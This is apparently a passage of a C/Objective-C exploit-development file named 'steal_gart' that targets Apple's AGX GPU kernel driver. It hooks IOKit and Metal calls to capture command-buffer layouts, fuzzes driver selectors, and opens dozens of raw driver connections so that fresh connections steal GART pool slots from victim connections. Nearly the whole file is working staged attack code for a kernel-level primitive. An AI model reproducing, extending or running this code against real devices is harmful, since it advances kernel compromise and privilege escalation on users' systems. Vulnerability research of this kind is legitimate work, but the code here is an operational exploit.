static kern_return_t hook_IOGPUCommandQueueSubmitCommandBuffers(void *q, uint64_t a1, const void *cbs, size_t cbSz, uint32_t *outStatus) {
    if (g_capActive && !g_capDone && cbs && cbSz >= 0x40 && cbSz <= 0x400) {
        g_capSIn[0] = a1; // note: x1 is passed in w1
        g_capSIn[1] = (uint64_t)q;
        g_capSIn[2] = cbSz;
        g_capSIn[3] = cbs ? *(const uint64_t*)cbs : 0;
        memcpy(g_capCb, cbs, cbSz > sizeof(g_capCb) ? sizeof(g_capCb) : cbSz);
        g_capCbSz = cbSz;
        g_capDone = 1;
    }
    kern_return_t kr = g_origSubmit(q, a1, cbs, cbSz, outStatus);
    if (g_capActive) {
        sg_log("[CAPTURE] IOGPUCommandQueueSubmitCommandBuffers ret kr=0x%x outStatus=%u", kr, outStatus ? *outStatus : 0xdead);
    }
    return kr;
}

typedef kern_return_t (*IOCallMethodFn)(io_connect_t, uint32_t, const uint64_t*, uint32_t, const void*, size_t, uint64_t*, uint32_t*, void*, size_t*);
static IOCallMethodFn g_origIOCallMethod = NULL;
static kern_return_t hook_IOConnectCallMethod(io_connect_t conn, uint32_t sel, const uint64_t *in, uint32_t inCnt,
                                             const void *stIn, size_t stInSz, uint64_t *out, uint32_t *outCnt,
                                             void *stOut, size_t *stOutSz) {
    if (g_capActive && g_ioCapCount < 40) {
        int dump = (sel == 25 || sel == 29 || sel == 6 || sel == 7) ? 1 : 0;
        if (dump) {
            g_ioCapCount++;
            sg_log("[IOCAP] sel=%u inCnt=%u stInSz=%#zx outCnt=%u stOutSz=%#zx", sel, inCnt, stInSz, outCnt ? *outCnt : 0, stOutSz ? *stOutSz : 0);
            if (in && inCnt) {
                char b[256]; int p = 0;
                for (uint32_t i = 0; i < inCnt && i < 8; i++) p += snprintf(b+p, sizeof(b)-p, "%#llx ", (unsigned long long)in[i]);
                sg_log("[IOCAP]   sIn: %s", b);
            }
            if (stIn && stInSz) {
                size_t n = stInSz < 0x80 ? stInSz : 0x80;
                char b[512]; int p = 0;
                for (size_t i = 0; i < n; i++) p += snprintf(b+p, sizeof(b)-p, "%02x", ((const unsigned char*)stIn)[i]);
                sg_log("[IOCAP]   stIn(%zu): %s", stInSz, b);
            }
        }
    }
    return g_origIOCallMethod(conn, sel, in, inCnt, stIn, stInSz, out, outCnt, stOut, stOutSz);
}

typedef struct { const void *replacer; const void *replacee; } SgInterpose;
__attribute__((section("__DATA,__interpose")))
static const SgInterpose g_interposeList[] = {
    { (const void*)hook_IOGPUCommandQueueSubmitCommandBuffers, (const void*)&IOGPUCommandQueueSubmitCommandBuffers },
    { (const void*)hook_IOConnectCallMethod, (const void*)&IOConnectCallMethod },
};

static void capture_golden_cb(void) {
    sg_log("=== Golden cbEntry capture via Metal ===");
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        if (!dev) { sg_log("no default MTLDevice"); return; }
        id<MTLCommandQueue> q = [dev newCommandQueue];
        id<MTLBuffer> buf = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        NSURL *libURL = [NSBundle.mainBundle URLForResource:@"s2" withExtension:@"metallib"];
        NSError *err = nil;
        id<MTLLibrary> lib = libURL ? [dev newLibraryWithURL:libURL error:&err] : nil;
        if (!lib) lib = [dev newLibraryWithSource:@"#include <metal_stdlib>\nusing namespace metal;\nkernel void k(device uint *b [[buffer(0)]]) { b[0] += 1; }\n" options:nil error:&err];
        id<MTLFunction> fn = lib ? [lib newFunctionWithName:@"s2_touch"] : nil;
        if (!fn && lib) fn = [lib newFunctionWithName:@"k"];
        id<MTLComputePipelineState> pso = fn ? [dev newComputePipelineStateWithFunction:fn error:&err] : nil;
        sg_log("capture setup: dev=%p q=%p lib=%p pso=%p err=%s", dev, q, lib, pso, err ? err.localizedDescription.UTF8String : "none");
        // Warm useResource
        {
            id<MTLCommandBuffer> cb = [q commandBuffer];
            id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
            if (pso && enc) { [enc setComputePipelineState:pso]; [enc setBuffer:buf offset:0 atIndex:0]; [enc useResource:buf usage:MTLResourceUsageRead|MTLResourceUsageWrite]; [enc dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(32,1,1)]; }
            [enc endEncoding];
            g_capActive = 1;
            [cb commit];
            [cb waitUntilCompleted];
            g_capActive = 0;
            sg_log("warm CB status=%lu", (unsigned long)cb.status);
        }
        // Second clean commit with capture active
        g_capDone = 0;
        {
            id<MTLCommandBuffer> cb = [q commandBuffer];
            id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
            if (pso && enc) { [enc setComputePipelineState:pso]; [enc setBuffer:buf offset:0 atIndex:0]; [enc useResource:buf usage:MTLResourceUsageRead|MTLResourceUsageWrite]; [enc dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(32,1,1)]; }
            [enc endEncoding];
            g_capActive = 1;
            [cb commit];
            [cb waitUntilCompleted];
            g_capActive = 0;
            sg_log("captured cb.status=%lu capDone=%d cbSz=%zu", (unsigned long)cb.status, g_capDone, g_capCbSz);
        }
        if (g_capDone) {
            char b[512]; int p = 0;
            for (size_t i = 0; i < g_capCbSz && i < 0x80; i++) p += snprintf(b+p, sizeof(b)-p, "%02x", g_capCb[i]);
            sg_log("GOLDEN CB hex: %s", b);
            uint32_t *w = (uint32_t*)g_capCb;
            uint64_t *dw = (uint64_t*)g_capCb;
            for (int i = 0; i < 16; i += 2) sg_log("  cbEntry[%#x]: u32=%#x %#x  u64=%#llx", i*4, w[i], w[i+1], (unsigned long long)dw[i/2]);
        }
    }
}

static void run_stage2_steal_old(uint64_t param, const char *mode) {
    uint32_t nConns = 68;
    if (param > 0) nConns = (uint32_t)param;
    sg_log("=== STAGE 2B (raw type=1 68-conn pool steal probe) nConns=%u mode=%s ===", nConns, mode ? mode : "");
    const char *svcName = NULL;
    io_service_t svc = find_agx_service(&svcName);
    if (!svc) { sg_log("no AGX service"); return; }

    RawNode *nodes = (RawNode *)calloc(nConns, sizeof(RawNode));
    uint32_t ok = 0;
    for (uint32_t i = 0; i < nConns; i++) {
        if (raw_setup_node(svc, &nodes[i], 1) == 0) ok++;
        else sg_log("  node[%u] setup failed conn=%#x", i, nodes[i].conn);
    }
    sg_log("Opened %u/%u independent type=1 conns with queues + 2 raw resources each.", ok, nConns);

    // Phase A: first 1 connection test both zero-rec and valid-seg-rec variants to observe out0 codes.
    if (nConns > 0) {
        int o0 = 0; uint32_t ms = 0;
        int kr1 = raw_submit25(&nodes[0], 0, &o0, &ms);
        sg_log("  node[0] zero-rec sel25 -> kr=0x%x out0=%d ms=%u", kr1, o0, ms);
        int kr2 = raw_submit25(&nodes[0], 1, &o0, &ms);
        sg_log("  node[0] segRec(ridA=%u ridB=%u cpuB=%p) sel25 -> kr=0x%x out0=%d ms=%u",
               nodes[0].ridA, nodes[0].ridB, (void*)nodes[0].cpuB, kr2, o0, ms);
        usleep(200 * 1000);
    }

    // Phase B: occupy pool slots on conns 1..63 (use zero-rec on odd/even mix? Use fillSeg=1 on first half and 0 on second to compare)
    uint32_t okSubmit = 0;
    for (uint32_t i = 1; i < nConns && i <= 63; i++) {
        int o0 = 0; uint32_t ms = 0;
        int useSeg = (mode && strstr(mode, "segall=1")) ? 1 : 0;
        int kr = raw_submit25(&nodes[i], useSeg, &o0, &ms);
        if (kr == 0) okSubmit++;
        if (i < 5 || (i % 10) == 3) {
            sg_log("  occupy conn[%u] qid=%u ridA=%u ridB=%u -> sel25 kr=0x%x out0=%d ms=%u", i, nodes[i].qid, nodes[i].ridA, nodes[i].ridB, kr, o0, ms);
        }
    }
    sg_log("PhaseB occupy sel25 kr=0 count=%u (conns 1..%u).", okSubmit, nConns <= 63 ? nConns-1 : 63);

    // Phase C: fresh conns 64..67 submit -> potential pool steal!
    for (uint32_t i = 64; i < nConns && i < 68; i++) {
        int o0 = 0; uint32_t ms = 0;
        int kr = raw_submit25(&nodes[i], 0, &o0, &ms);
        sg_log("  TRIGGER conn[%u] fresh GART -> sel25 kr=0x%x out0=%d ms=%u", i, kr, o0, ms);
        usleep(100 * 1000);
    }

    // Phase D: inspect GART state indirectly via sel 2 / resource mapping on victim conn 0 and conn 1.
    // Re-submit on conn 0 and conn 1 to see if behavior changed after being stolen.
    for (uint32_t i = 0; i < 3 && i < nConns; i++) {
        int o0 = 0; uint32_t ms = 0;
        int kr = raw_submit25(&nodes[i], 0, &o0, &ms);
        sg_log("  post-steal conn[%u] zero-rec sel25 -> kr=0x%x out0=%d ms=%u", i, kr, o0, ms);
    }
    sg_log("=== STAGE 2B DONE (all %u conns kept open, not closed) ===", nConns);
}


static int sg_submit_raw_cb(uint32_t conn, uint64_t qid, const uint8_t *cb, size_t cbSz, int *out0) {
    uint64_t sIn[4] = { qid, 0, 1, (uint64_t)cbSz };
    uint64_t so[4] = {0,0,0,0}; uint32_t soc = 1;
    size_t stOutCap = 0x40; uint8_t stOut[0x40];
    memset(stOut, 0, sizeof(stOut));
    int kr = sg_call_raw(conn, 25, sIn, 4, cb, cbSz, so, &soc, stOut, &stOutCap, 3000);
    if (out0) *out0 = (int)(uint32_t)so[0];
    return kr;
}

static void run_stage2_steal(uint64_t param, const char *mode) {
    // If explicit old mode requested, run old
    if (mode && strstr(mode, "old=1")) { run_stage2_steal_old(param, mode); return; }

    capture_golden_cb();
    uint8_t golden[0x40];
    memset(golden, 0, sizeof(golden));
    if (g_capDone && g_capCbSz >= 0x40) {
        memcpy(golden, g_capCb, 0x40);
    } else {
        sg_log("No golden captured; aborting before pool loop.");
        return;
    }

    uint32_t nConns = 68;
    if (param > 0) nConns = (uint32_t)param;
    sg_log("=== STAGE 2C (golden-cb type=1 pool steal) nConns=%u ===", nConns);
    const char *svcName = NULL;
    io_service_t svc = find_agx_service(&svcName);
    if (!svc) return;

    RawNode *nodes = (RawNode *)calloc(nConns, sizeof(RawNode));
    uint32_t ok = 0;
    for (uint32_t i = 0; i < nConns; i++) {
        if (raw_setup_node(svc, &nodes[i], 1) == 0) ok++;
    }
    sg_log("Opened %u/%u raw conns (rids per conn: ridA=%u ridB=%u)", ok, nConns, nodes[0].ridA, nodes[0].ridB);

    // Variant testing on node[0]:
    // V1: golden verbatim
    // V2: golden with +0x00/+0x04/+0x08/+0x20 rids remapped (if nonzero) to local ridA/ridB
    uint8_t cbV[0x40];
    int o0 = 0;
    memcpy(cbV, golden, 0x40);
    int kr = sg_submit_raw_cb(nodes[0].conn, nodes[0].qid, cbV, 0x40, &o0);
    sg_log("node[0] V1 golden-verbatim sel25 -> kr=0x%x out0=%d", kr, o0);
    usleep(100*1000);

    memcpy(cbV, golden, 0x40);
    uint32_t *cw = (uint32_t*)cbV;
    for (int f = 0; f < 4; f++) {
        if (cw[f] != 0) cw[f] = (f & 1) ? nodes[0].ridB : nodes[0].ridA;
    }
    kr = sg_submit_raw_cb(nodes[0].conn, nodes[0].qid, cbV, 0x40, &o0);
    sg_log("node[0] V2 golden-remap-rids (%u,%u) sel25 -> kr=0x%x out0=%d", nodes[0].ridA, nodes[0].ridB, kr, o0);
    usleep(200*1000);

    // Choose best variant: prefer one with out0==0
    int useV2 = (kr == 0 && o0 == 0);
    // Also test V2 zeroed optional rid fields if needed
    for (uint32_t i = 1; i < nConns && i <= 63; i++) {
        uint8_t rcb[0x40];
        memcpy(rcb, golden, 0x40);
        uint32_t *rw = (uint32_t*)rcb;
        for (int f = 0; f < 4; f++) {
            if (useV2 && rw[f] != 0) rw[f] = (f & 1) ? nodes[i].ridB : nodes[i].ridA;
        }
        int r0 = 0;
        int rkr = sg_submit_raw_cb(nodes[i].conn, nodes[i].qid, rcb, 0x40, &r0);
        if (i < 6 || (i % 10) == 3 || r0 != o0) {
            sg_log("  occupy conn[%u] -> kr=0x%x out0=%d", i, rkr, r0);
        }
        usleep(5*1000);
    }
    sg_log("PhaseB occupy loop finished (63 conns). Waiting 300ms for GPU completion...");
    usleep(300*1000);

    for (uint32_t i = 64; i < nConns && i < 68; i++) {
        uint8_t rcb[0x40];
        memcpy(rcb, golden, 0x40);
        uint32_t *rw = (uint32_t*)rcb;
        for (int f = 0; f < 4; f++) {
            if (useV2 && rw[f] != 0) rw[f] = (f & 1) ? nodes[i].ridB : nodes[i].ridA;
        }
        int r0 = 0;
        int rkr = sg_submit_raw_cb(nodes[i].conn, nodes[i].qid, rcb, 0x40, &r0);
        sg_log("  TRIGGER conn[%u] fresh GART -> kr=0x%x out0=%d", i, rkr, r0);
        usleep(100*1000);
    }
    // Check victim conn 0 behavior
    {
        int r0 = 0;
        int rkr = sg_submit_raw_cb(nodes[0].conn, nodes[0].qid, golden, 0x40, &r0);
        sg_log("post-steal node[0] golden-verbatim -> kr=0x%x out0=%d", rkr, r0);
    }
    sg_log("=== STAGE 2C DONE (all %u conns kept open) ===", nConns);
}


#include <objc/runtime.h>
#include <objc/message.h>

static IMP g_origFillArgs = NULL;
static int g_swzCaptured = 0;
static uint8_t g_swzCb[0x40];

static void swz_fillCommandBufferArgs(id self, SEL _cmd, void *outArgs, id q) {
    ((void(*)(id, SEL, void*, id))g_origFillArgs)(self, _cmd, outArgs, q);
    if (g_swzCaptured == 0 && outArgs) {
        memcpy(g_swzCb, outArgs, 0x40);
        g_swzCaptured = 1;
        uint32_t *w = (uint32_t*)g_swzCb;
        uint64_t *dw = (uint64_t*)g_swzCb;
        sg_log("[SWIZZLE] fillCommandBufferArgs args ptr=%p q=%p", outArgs, q);
        for (int i = 0; i < 8; i++) {
            sg_log("[SWIZZLE]   +%02x: u32=%#x u64(if8)=%#llx", i*8, w[i*2], (unsigned long long)dw[i]);
        }
        char hx[160]; int p = 0;
        for (int i = 0; i < 64; i++) p += snprintf(hx+p, sizeof(hx)-p, "%02x", g_swzCb[i]);
        sg_log("[SWIZZLE] raw64=%s", hx);
        // Also dump self ivars briefly to find resource IDs used in namespace
    }
}

static void run_stage2d(void) {
    sg_log("=== STAGE 2D: swizzle fillCommandBufferArgs + multi-device empty/blit CB ===");
    @autoreleasepool {
        // 1. Find AGX...FamilyCommandBuffer class implementing fillCommandBufferArgs:commandQueue:
        SEL selFill = NSSelectorFromString(@"fillCommandBufferArgs:commandQueue:");
        const char *clsNames[] = { "AGXG18PFamilyCommandBuffer", "AGXG18GFamilyCommandBuffer", "IOGPUMetalCommandBuffer", NULL };
        Class targetCls = NULL;
        for (int i = 0; clsNames[i]; i++) {
            Class c = objc_getClass(clsNames[i]);
            sg_log("  class %s -> %p", clsNames[i], (__bridge void*)c);
            if (c && class_getInstanceMethod(c, selFill)) { targetCls = c; break; }
        }
        id<MTLDevice> dev0 = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q0 = [dev0 newCommandQueue];
        id<MTLCommandBuffer> sampleCb = [q0 commandBuffer];
        Class dynCls = object_getClass(sampleCb);
        sg_log("  sample CB class = %s (%p), responds fill=%d", class_getName(dynCls), (__bridge void*)dynCls, class_respondsToSelector(dynCls, selFill) ? 1 : 0);
        Method m = class_getInstanceMethod(dynCls, selFill);
        if (m) {
            g_origFillArgs = method_getImplementation(m);
            method_setImplementation(m, (IMP)swz_fillCommandBufferArgs);
            sg_log("  swizzled IMP %p on %s", (void*)g_origFillArgs, class_getName(dynCls));
            // Submit compute CB with resource use to populate rids
            id<MTLBuffer> b0 = [dev0 newBufferWithLength:0x10000 options:MTLResourceStorageModeShared];
            NSURL *libURL = [NSBundle.mainBundle URLForResource:@"s2" withExtension:@"metallib"];
            id<MTLLibrary> lib = [dev0 newLibraryWithURL:libURL error:nil];
            id<MTLFunction> fn = [lib newFunctionWithName:@"s2_touch"];
            id<MTLComputePipelineState> pso = fn ? [dev0 newComputePipelineStateWithFunction:fn error:nil] : nil;
            for (int k = 0; k < 2; k++) {
                g_swzCaptured = 0;
                id<MTLCommandBuffer> cb = [q0 commandBuffer];
                id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                if (pso && enc) { [enc setComputePipelineState:pso]; [enc setBuffer:b0 offset:0 atIndex:0]; [enc useResource:b0 usage:MTLResourceUsageRead|MTLResourceUsageWrite]; [enc dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(32,1,1)]; }
                [enc endEncoding];
                [cb commit];
                [cb waitUntilCompleted];
                sg_log("  submit %d status=%lu captured=%d", k, (unsigned long)cb.status, g_swzCaptured);
            }
            // Also capture empty CB (no encoder)
            g_swzCaptured = 0;
            id<MTLCommandBuffer> ecb = [q0 commandBuffer];
            [ecb commit];
            [ecb waitUntilCompleted];
            sg_log("  empty CB status=%lu captured=%d (if 0, Metal skips fill for empty CB)", (unsigned long)ecb.status, g_swzCaptured);
            method_setImplementation(m, g_origFillArgs);
        }

        // 2. Test multi-device (initWithAcceleratorPort:) EMPTY CB and BLIT CB on inst[1] and inst[2]
        io_service_t svc = find_agx_service(NULL);
        Class devCls = object_getClass(dev0);
        id<MTLDevice> mdevs[5] = {nil,nil,nil,nil,nil};
        for (int i = 0; i < 4; i++) {
            mdevs[i] = ((id(*)(id, SEL, io_service_t))objc_msgSend)([devCls alloc], @selector(initWithAcceleratorPort:), svc);
            sg_log("  mdev[%d]=%p", i, mdevs[i]);
        }
        for (int i = 1; i < 3; i++) {
            @try {
                id<MTLCommandQueue> q = [mdevs[i] newCommandQueue];
                id<MTLCommandBuffer> cb = [q commandBuffer];
                sg_log("  mdev[%d] empty CB created %p, committing...", i, cb);
                fflush(stdout);
                [cb commit];
                [cb waitUntilCompleted];
                sg_log("  mdev[%d] empty CB status=%lu OK (no crash)", i, (unsigned long)cb.status);
                // Now blit encoder
                id<MTLBuffer> srcB = [mdevs[i] newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
                id<MTLBuffer> dstB = [mdevs[i] newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
                id<MTLCommandBuffer> cb2 = [q commandBuffer];
                sg_log("  mdev[%d] creating blitCommandEncoder...", i);
                fflush(stdout);
                id<MTLBlitCommandEncoder> be = [cb2 blitCommandEncoder];
                sg_log("  mdev[%d] blit enc=%p", i, be);
                if (be) {
                    [be copyFromBuffer:srcB sourceOffset:0 toBuffer:dstB destinationOffset:0 size:0x1000];
                    [be endEncoding];
                }
                [cb2 commit];
                [cb2 waitUntilCompleted];
                sg_log("  mdev[%d] blit CB status=%lu OK (no crash)", i, (unsigned long)cb2.status);
            } @catch (NSException *e) {
                sg_log("  mdev[%d] EXCEPTION: %s", i, e.reason.UTF8String);
            }
        }
    }
    sg_log("=== STAGE 2D DONE ===");
}


static void run_stage2e(void) {
    sg_log("=== STAGE 2E: namespace rid discovery matrix on single conn ===");
    const char *svcName = NULL;
    io_service_t svc = find_agx_service(&svcName);
    if (!svc) return;
    RawNode n;
    memset(&n, 0, sizeof(n));
    if (raw_setup_node(svc, &n, 0) != 0) { sg_log("raw_setup failed"); return; }
    uint32_t rids[8] = {0}; uint64_t vas[8] = {0}; void *cpus[8] = {0};
    for (int k = 0; k < 6; k++) {
        uint8_t rIn[0x68]; memset(rIn, 0, sizeof(rIn));
        *(uint64_t*)(rIn + 0x48) = 0x10000;
        uint8_t rOut[0x80]; size_t rOutSz = 0x80;
        int kr = sg_call_raw(n.conn, 8, NULL, 0, rIn, sizeof(rIn), NULL, NULL, rOut, &rOutSz, 2000);
        uint32_t rid = *(uint32_t*)(rOut + 0x24);
        uint64_t va = *(uint64_t*)rOut;
        void *cpu = *(void**)(rOut + 8);
        rids[k] = rid; vas[k] = va; cpus[k] = cpu;
        sg_log("  created res[%d]: kr=0x%x rid=%u va=%#llx cpu=%p", k, kr, rid, (unsigned long long)va, cpu);
    }
    // Also check queue-created default rids 1..4 via cbEntry on queue before creating any (we already created 6, some may overlap)
    // 1) Matrix rA, rB in 0..8 for cbEntry with zeros elsewhere
    for (uint32_t rA = 0; rA <= 8; rA++) {
        for (uint32_t rB = 0; rB <= 8; rB++) {
            uint8_t cb[0x40]; memset(cb, 0, sizeof(cb));
            *(uint32_t*)(cb + 0x00) = rA;
            *(uint32_t*)(cb + 0x04) = rB;
            int o0 = -1;
            uint64_t sIn[4] = { n.qid, 0, 1, 0x40 };
            uint64_t so[2] = {0,0}; uint32_t soc = 1;
            int kr = sg_call_raw(n.conn, 25, sIn, 4, cb, 0x40, so, &soc, NULL, NULL, 2000);
            o0 = (int)(uint32_t)so[0];
            if (o0 != 9 || kr != 0) {
                sg_log("  MATRIX rA=%u rB=%u -> kr=0x%x out0=%d", rA, rB, kr, o0);
            }
        }
    }
    sg_log("Matrix scan done (only printed non-9 results).");

    // 2) Test sel 12 (sIn={a, b}, stOutSz=0x10) to map resources into namespace
    uint32_t s12pairs[][2] = { {1,0}, {1,1}, {1,2}, {0,1}, {2,1} };
    for (int t = 0; t < 5; t++) {
        uint64_t sin12[2] = { s12pairs[t][0], s12pairs[t][1] };
        uint8_t so12buf[0x20]; memset(so12buf, 0xAA, sizeof(so12buf)); uint8_t *so12 = so12buf;
        size_t soSz = 0x10;
        int kr = sg_call_raw(n.conn, 12, sin12, 2, NULL, 0, NULL, NULL, so12, &soSz, 2000);
        uint64_t *q = (uint64_t*)so12;
        uint32_t *w = (uint32_t*)so12;
        sg_log("  sel12 (%llu,%llu) -> kr=0x%x stOut qwords=%#llx %#llx (u32: %#x %#x %#x %#x)",
               (unsigned long long)sin12[0], (unsigned long long)sin12[1], kr,
               (unsigned long long)q[0], (unsigned long long)q[1], w[0], w[1], w[2], w[3]);
    }

    // 3) Also test sel 32,33,34 (sIn=2 or 1) and sel 22 (variable stIn)
    for (uint32_t sel = 32; sel <= 34; sel++) {
        uint64_t sinx[4] = {1, 0, 0, 0};
        uint64_t outx[4] = {0,0,0,0}; uint32_t outc = 2;
        int kr = sg_call_raw(n.conn, sel, sinx, 2, NULL, 0, outx, &outc, NULL, NULL, 2000);
        sg_log("  sel%u sIn={1,0} -> kr=0x%x out0=%#llx out1=%#llx", sel, kr, (unsigned long long)outx[0], (unsigned long long)outx[1]);
    }
    sg_log("=== STAGE 2E DONE ===");
}


// ---------------- Stage 2F: pool_alloc occupancy + steal probe via 70 raw type=1 conns ----------------
static int raw_sel12_once(RawNode *n, uint64_t a, uint64_t b, uint32_t *outId12) {
    uint64_t sin12[2] = { a, b };
    uint8_t so12[0x20]; memset(so12, 0, sizeof(so12)); size_t soSz = 0x10;
    int kr = sg_call_raw(n->conn, 12, sin12, 2, NULL, 0, NULL, NULL, so12, &soSz, 2000);
    if (kr != 0) return kr;
    if (outId12) *outId12 = *(uint32_t *)(so12 + 0xc);
    return 0;
}

static int raw_submit25_rec(RawNode *n, uint32_t r0, uint32_t r1, uint32_t *statusOut, uint32_t *msOut) {
    uint64_t sIn[4] = { n->qid, 0, 1, 0x40 };
    uint8_t rec[0x40]; memset(rec, 0, sizeof(rec));
    *(uint32_t *)(rec + 0x00) = r0;
    *(uint32_t *)(rec + 0x04) = r1;
    uint64_t so[2] = { 0xdeadbeef, 0 };
    uint32_t soc = 1;
    struct timespec t0, t1; clock_gettime(CLOCK_MONOTONIC, &t0);
    int kr = sg_call_raw(n->conn, 25, sIn, 4, rec, sizeof(rec), so, &soc, NULL, NULL, 3000);
    clock_gettime(CLOCK_MONOTONIC, &t1);
    if (msOut) *msOut = (uint32_t)((t1.tv_sec - t0.tv_sec) * 1000 + (t1.tv_nsec - t0.tv_nsec) / 1000000);
    if (statusOut) *statusOut = (uint32_t)so[0];
    return kr;
}

static void run_stage2f(void) {
    sg_log("=== STAGE 2F: 70-conn pool_alloc occupancy + steal probe ===");
    const char *svcName = NULL;
    io_service_t svc = find_agx_service(&svcName);
    if (!svc) { sg_log("no agx svc"); return; }

    enum { NCONN = 72 };
    static RawNode nodes[NCONN];
    memset(nodes, 0, sizeof(nodes));
    int ok = 0;
    for (int i = 0; i < NCONN; i++) {
        if (raw_setup_node(svc, &nodes[i], 0) != 0) {
            sg_log("conn[%d] setup failed (stopped at %d ok)", i, ok);
            break;
        }
        uint32_t id12 = 0;
        int kr12 = raw_sel12_once(&nodes[i], 1, 0x10000, &id12);
        if (kr12 != 0) {
            sg_log("conn[%d] sel12 failed kr=0x%x", i, kr12);
            break;
        }
        ok++;
    }
    sg_log("setup complete: %d/%d conns ready (each has qid + nq + sel12 id=1)", ok, NCONN);
    if (ok < 64) { sg_log("not enough conns, abort"); return; }

    // Phase 1: submit 1 CB on conns 0..62 (63 distinct GARTs) to occupy slots 1..63 (refcount->0 after completion)
    int st0 = 0, stOther = 0;
    for (int i = 0; i < 63; i++) {
        uint32_t st = 0xffff, ms = 0;
        int kr = raw_submit25_rec(&nodes[i], 1, 1, &st, &ms);
        if (kr == 0 && st == 0) st0++; else stOther++;
        if (i < 3 || i == 62 || kr != 0 || st != 0) {
            sg_log("occupy conn[%d] qid=%u sel25 kr=0x%x st=%u ms=%u", i, nodes[i].qid, kr, st, ms);
        }
    }
    sg_log("Phase1 occupy 0..62 summary: status0=%d other=%d", st0, stOther);
    usleep(300 * 1000); // let descriptors complete so refcount drops to 0 while owner[ctx] stays

    // Phase 2: submit on fresh conns 63..69 (7 brand-new GARTs, never submitted before) -> should steal if slots full
    int p2_ok = 0;
    for (int i = 63; i < 70; i++) {
        uint32_t st = 0xffff, ms = 0;
        int kr = raw_submit25_rec(&nodes[i], 1, 1, &st, &ms);
        sg_log("steal-try fresh conn[%d] qid=%u sel25 kr=0x%x st=%u ms=%u", i, nodes[i].qid, kr, st, ms);
        if (kr == 0 && st == 0) p2_ok++;
    }
    sg_log("Phase2 fresh 63..69 status0 count=%d/7", p2_ok);
    usleep(200 * 1000);

    // Phase 3: resubmit on ALL conns 0..69 (2nd CB per conn). A victim whose contextID became -1 must re-run pool_alloc.
    for (int i = 0; i < 70; i++) {
        uint32_t st = 0xffff, ms = 0;
        int kr = raw_submit25_rec(&nodes[i], 1, 1, &st, &ms);
        if (kr != 0 || st != 0 || i < 5 || (i >= 62 && i < 66) || i >= 69) {
            sg_log("resubmit conn[%d] kr=0x%x st=%u ms=%u%s", i, kr, st, ms,
                   (kr != 0 || st != 0) ? "  <-- ANOMALY" : "");
        }
    }
    // Phase 4: even more fresh conns 70..71 (or extra rounds on 0..9) to stress pool
    for (int r = 0; r < 3; r++) {
        for (int i = 0; i < 10; i++) {
            uint32_t st = 0xffff, ms = 0;
            int kr = raw_submit25_rec(&nodes[i], 1, 1, &st, &ms);
            if (kr != 0 || st != 0) sg_log("stress r=%d conn[%d] kr=0x%x st=%u", r, i, kr, st);
        }
    }
    sg_log("=== STAGE 2F DONE (all %d conns still open, closing via exit) ===", ok);
}

int steal_gart_run_stage(uint32_t stage, uint64_t param, const char *mode,
                         char *outLog, size_t outLogSize) {
    pthread_mutex_lock(&g_logMu);
    g_logLen = 0;
    g_logBuf[0] = '\0';
    pthread_mutex_unlock(&g_logMu);

    if (stage == 1) {
        run_stage1_default();
    } else if (stage == 2) {
        if (mode && strstr(mode, "s2c=1")) run_stage2_steal(param, mode);
        else if (mode && strstr(mode, "s2d=1")) run_stage2d();
        else run_stage2f();
    } else {
        sg_log("unknown stage %u", stage);
    }

    if (outLog && outLogSize > 0) {
        pthread_mutex_lock(&g_logMu);
        size_t cp = g_logLen < outLogSize - 1 ? g_logLen : outLogSize - 1;
        memcpy(outLog, g_logBuf, cp);
        outLog[cp] = '\0';
        pthread_mutex_unlock(&g_logMu);
    }
    return 0;
}

uint32_t steal_gart_victim_connect(void) { return g_victimConn; }
uint32_t steal_gart_victim_gart_hint(void) { return g_victimGartHint; }
